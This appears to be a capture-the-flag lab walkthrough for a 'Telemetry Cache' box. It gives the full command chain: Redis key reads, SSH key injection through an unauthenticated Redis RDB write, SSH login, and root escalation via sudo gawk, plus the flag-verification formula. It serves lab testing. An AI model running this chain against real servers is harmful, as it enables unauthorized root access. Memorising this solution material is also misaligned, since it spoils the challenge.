# Fathomline — Telemetry Cache: live-platform walkthrough

Verified end to end through a real orchestrator-provisioned instance
(Docker backend), attacking entirely from outside the container. A
genuine unauthenticated-Redis RCE (RDB-write SSH key injection), a
real SSH foothold with the planted key, and a real `gawk` GTFOBins
root escalation. No bugs found. All 10 flags cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}")[:10]` wrapped in `HLC{...}`.

**Gotcha worth knowing**: flag 6 (`telemetry:alerts:firstlogin`) is
set by a watcher that polls for a `tcache`-owned process parented by
`sshd` every 2 seconds — a quick `ssh ... "cat file"` that exits
immediately can race past that window and never trip the alert. Open
the session with a few seconds of `sleep` in the remote command (or
just hold it open) while polling the key.

## Full verified chain

```
redis-cli -h <host> -p <redis_port> GET cache:banner           # Flag 1
redis-cli -h <host> -p <redis_port> GET ops:writepaths          # Flag 2
redis-cli -h <host> -p <redis_port> GET ops:debug                # Flag 3

# Real unauthenticated-Redis RCE: plant an SSH key via an RDB SAVE
ssh-keygen -t ed25519 -N "" -f /tmp/id
printf "\n\n%s\n\n" "$(cat /tmp/id.pub)" | redis-cli -h <host> -p <redis_port> -x set sshkey
redis-cli -h <host> -p <redis_port> config set dir /home/tcache/.ssh
redis-cli -h <host> -p <redis_port> config set dbfilename authorized_keys
redis-cli -h <host> -p <redis_port> save

redis-cli -h <host> -p <redis_port> GET telemetry:alerts:hijack      # Flag 4 (watcher sees the CONFIG redirect)
redis-cli -h <host> -p <redis_port> GET telemetry:alerts:keywrite    # Flag 5 (watcher sees authorized_keys written)

ssh -i /tmp/id tcache@<host> -p <ssh_port> "sleep 8; cat user.txt; cat notes.txt"
# while that session is open:
redis-cli -h <host> -p <redis_port> GET telemetry:alerts:firstlogin  # Flag 6 (watcher sees the live SSH session)
# user.txt -> Flag 7, notes.txt -> Flag 8 + hint toward passwordless sudo on `gawk`

ssh -i /tmp/id tcache@<host> -p <ssh_port> \
  "sudo gawk 'BEGIN {system(\"cat /var/log/telemetrycache_ops.log; cat /root/root.txt\")}'"   # Flags 9-10
```

All 10 values were cross-checked directly against
`hmac.new(team_secret, f"fathomline-expert-telemetrycache:{n}", sha256).hexdigest()[:10]`
for n=1..10 and matched exactly.
